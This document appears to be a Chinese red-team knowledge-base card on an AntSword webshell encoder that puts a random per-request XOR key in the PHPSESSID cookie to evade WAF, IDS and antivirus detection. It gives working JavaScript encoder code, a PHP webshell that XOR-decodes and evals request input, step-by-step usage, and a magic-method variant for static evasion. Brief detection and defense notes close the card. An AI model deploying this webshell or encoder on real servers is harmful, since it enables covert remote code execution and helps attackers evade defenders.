---
id: web-php-rce-webshell-random-cookie-dynamic-key-xor-encoder
title: 蚁剑随机 Cookie 动态密钥编码器：每次请求用 PHPSESSID 头承载随机 XOR 密钥，规避固定密钥与握手流量特征
type: scenario
domain: web
path: web/php/rce
technique: webshell-random-cookie-dynamic-key-xor-encoding
tags:
- php
- webshell
- antsword
- traffic-encoding
- xor
- cookie
- dynamic-key
- waf-bypass
- av-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1237
  verified_at: '2026-12-14T08:54:57+08:00'
  notes: 已对照原文核对：编码器经 ext.opts.httpConf 改写 Cookie/UA、随机 26 位 MD5 派生密钥写入 PHPSESSID、XOR+Base64 双向对称、D盾 0 检出与两次请求不同 PHPSESSID 回显均有原文/图片佐证；PoC 与原文一致（编码器补了 cipher 初值以自洽）。工具/手法类无组件版本，未设 affected_versions。免杀变体与既有魔术方法包裹卡关联正确。
url: /docs/web/php/rce/web-php-rce-webshell-random-cookie-dynamic-key-xor-encoder/
draft: false
kb_aliases:
- 随机 Cookie 秘钥编码器
- 动态密钥编码器
- PHPSESSID 作密钥
- Cookie 头传密钥
- 蚁剑动态秘钥
---

## 一句话结论

当 WAF/IDS 依据固定密钥、预置 sessionid 或握手交换特征识别蚁剑流量时，可在自定义编码器里为每次请求随机生成 26 位密钥并写入标准 `Cookie: PHPSESSID=<key>` 头（借编码器的 `ext.opts.httpConf.headers` 修改请求头），对 payload 做 XOR+Base64 后放入连接参数；服务端 WebShell 从 `$_COOKIE['PHPSESSID']` 取同一密钥异或还原再 `eval`。密钥随请求同行、长度伪装成 PHP session id、每请求变化，不引入可疑自定义头，也没有固定密钥可被指纹化。

## 原理

- **编码器可改请求头**：蚁剑编码器模块签名为 `(pwd, data, ext = {})`，`ext.opts.httpConf` 暴露本次请求的 body 与 headers；在编码器内直接写 `ext.opts.httpConf.headers['Cookie'] = ...` 即可改变实际发出的请求头（原文先用改 User-Agent 验证该通道）。
- **随机密钥生成与伪装**：用 `Math.random()` 生成随机串，取 MD5 后截取 26 个十六进制字符作为密钥——长度刻意模仿 PHP 默认 session id（26 位），并把 `PHPSESSID` 设为该值，使头部看起来像普通会话 Cookie 而非攻击特征。
- **加解密对称**：编码器把原始 payload（蚁剑放在 `data['_']`）Base64 后包成 `eval(base64_decode("..."));`，再与密钥逐字符 XOR（`key[i % 26]`），最后整体 Base64 放入连接参数 `data[pwd]` 并删除 `data['_']`；服务端 `base64_decode` 后按同一密钥 XOR 还原出 PHP 代码并 `eval`。XOR 对称性是两端无需交换状态即可各自计算的前提。
- **为什么规避检测**：固定密钥方案（如预置 AES 密钥/sessionid）存在人工握手或固定值，易被规则匹配；时间派生密钥方案不稳定。Cookie 是每个请求本来就变化的标准头，随机 PHPSESSID 不产生“多余字段”特征，且每次请求密钥不同，历史抓包中的密钥无法用于后续请求（但密钥与密文在同一请求内传输，本质是流量混淆而非端到端保密，抓到该请求即可解密）。
- **静态免杀变体**：服务端把解密逻辑放进类的 `__construct`、在 `__destruct` 里 `eval`，避免文件出现 `eval($_REQUEST[...])` 字面结构（与魔术方法包裹免杀的原理一致）。

## 触发条件

- 已落地可执行的 PHP WebShell（`eval` 可用），客户端为蚁剑且支持自定义编码器（`ext.opts.httpConf` 可读写）。
- WAF/IDS 对固定密钥、预置 sessionid、异常自定义头或明文命令有检测，但放行普通 PHPSESSID Cookie。
- 服务端能从同一请求读取 Cookie 头（同域同请求，无 Cookie 剥离/改写代理）。
- 编码器能替换连接参数（`data[pwd]`），蚁剑其他辅助参数仍按默认 Base64，必要时需手工适配。

## 利用步骤

1. 蚁剑新建编码器，先 `console.log(ext.opts.httpConf)` 确认可读取/修改请求 body 与 headers。
2. 编码器内生成随机 ID → MD5 → 截取 26 位作密钥，写入 `ext.opts.httpConf.headers['Cookie'] = 'PHPSESSID=' + key`。
3. 把 `data['_']` 做 Base64 后包进 `eval(base64_decode("..."));`，与密钥逐字节 XOR 再 Base64，赋给 `data[pwd]`，删除 `data['_']`。
4. 部署对应 WebShell：`base64_decode($_REQUEST[pwd])` → 从 `$_COOKIE['PHPSESSID']` 取密钥 → 逐字节 XOR → `eval`。
5. 蚁剑连接执行命令，Burp 中确认每次请求的 PHPSESSID 均不同、参数为高熵 Base64、响应正常回显。
6. 需要过静态查杀时，把解密与 `eval` 包进类的构造/析构方法后再扫描验证。

## PoC

编码器（蚁剑自定义模块，示意）：

```javascript
'use strict';
module.exports = (pwd, data, ext = {}) => {
  let randomID = `x${Math.random().toString(16).substr(2)}`;
  const crypto = require('crypto');
  let key = crypto.createHash('md5').update(randomID).digest('hex').substr(6);
  ext.opts.httpConf.headers['Cookie'] = 'PHPSESSID=' + key;
  key = key.split('').map(t => t.charCodeAt(0));
  let cipher = data['_'].split('').map(t => t.charCodeAt(0));
  for (let i = 0; i < cipher.length; i++) cipher[i] ^= key[i % 26];
  data[pwd] = Buffer.from(String.fromCharCode(...cipher)).toString('base64');
  delete data['_'];
  return data;
};
```

服务端 WebShell（原型，`test` 为连接密码）：

```php
<?php
@$post = base64_decode($_REQUEST['test']);
$key = @$_COOKIE['PHPSESSID'];
for ($i = 0; $i < strlen($post); $i++) {
    $post[$i] = $post[$i] ^ $key[$i % 26];
}
@eval($post);
```

静态免杀变体：把上述解码逻辑放入类的 `__construct()` 返回明文，`__destruct()` 中 `@eval(...)`。

## 变体与关联

- 变体：密钥可放其他常见头（User-Agent/Referer）或随机参数名，但可辨识度更高；PHPSESSID 长度伪装最自然。
- 变体：服务端用类/魔术方法包裹解密与 `eval`，对抗静态文件查杀。
- 关联：[[web-php-rce-webshell-rsa-traffic-encoder]]（固定 RSA 密钥对的流量加密编码器）、[[web-generic-file-upload-xor-split-key-loader-antsword]]（静态分离密钥 XOR loader）、[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（魔术方法包裹 eval 的静态免杀原理）。
- 边界：密钥与密文同请求传输，抓包方拿到请求即可解密；Cookie 值高熵/异常长度、Cookie 与 body 同时出现密文等组合仍可被关联检测；WAF 若对 eval 行为或 webshell 落地做 RASP 检测则无效。

## 检测与防御

- 检测：同一请求 Cookie 中出现非服务端签发的高熵 PHPSESSID，且 POST 参数为高熵 Base64；WebShell 文件存在 `$_COOKIE` 参与 XOR 循环后 `eval` 的结构；短时间同一来源大量变化 PHPSESSID 的请求。
- 防御：WAF 对 Cookie 与 body 做联合行为分析而非单点匹配；RASP/主机行为检测拦截 `eval` 执行；限制 webshell 落地与 eval 类函数；日志留存 Cookie 与请求体供溯源。
